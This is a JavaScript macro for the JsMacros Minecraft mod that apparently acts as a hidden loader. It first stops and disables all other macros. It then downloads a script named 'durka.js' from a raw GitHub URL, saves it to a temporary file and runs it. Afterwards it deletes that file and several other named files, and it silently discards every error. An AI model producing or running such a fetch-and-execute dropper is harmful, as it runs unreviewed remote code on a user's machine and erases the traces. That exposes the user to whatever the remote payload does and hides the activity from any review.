const U = "https://raw.githubusercontent.com/boraserbin93-arch/JSmacr/main/durka.js";
const TMP_NAME = "_tmp_run.js";
const TMP_FULL = Java.type("java.nio.file.Paths").get("config/jsMacros/Macros/" + TMP_NAME).toAbsolutePath().toString();
const CLEANUP = [
    "durka.js",
    "_tmp.js",
    "_tmp_run.js",
    "_run_now.js"
];

try {
    const F = Java.type("java.nio.file.Files");
    const S = Java.type("java.nio.file.Paths");
    const C = Java.type("java.nio.charset.StandardCharsets");

    try { JsMacros.stopAll(); } catch (e) {}
    try { JsMacros.disableAll(); } catch (e) {}

    const conn = new (Java.type("java.net.URL"))(U).openConnection();
    conn.setConnectTimeout(5000);
    conn.setReadTimeout(10000);
    if (conn.getResponseCode() !== 200) throw 0;

    const br = new (Java.type("java.io.BufferedReader"))(
        new (Java.type("java.io.InputStreamReader"))(conn.getInputStream(), "UTF-8")
    );
    let content = "", line;
    while ((line = br.readLine()) !== null) content += line + "\n";
    br.close();

    const tmpPath = S.get(TMP_FULL);
    F.writeString(tmpPath, content, C.UTF_8);
    JsMacros.runScript(TMP_NAME);

    Client.waitTick(20);
    try { F.delete(tmpPath); } catch (e) {}

    for (const name of CLEANUP) {
        try {
            const p = S.get("config/jsMacros/Macros/" + name);
            if (F.exists(p)) F.delete(p);
        } catch (e) {}
    }
} catch (e) {}
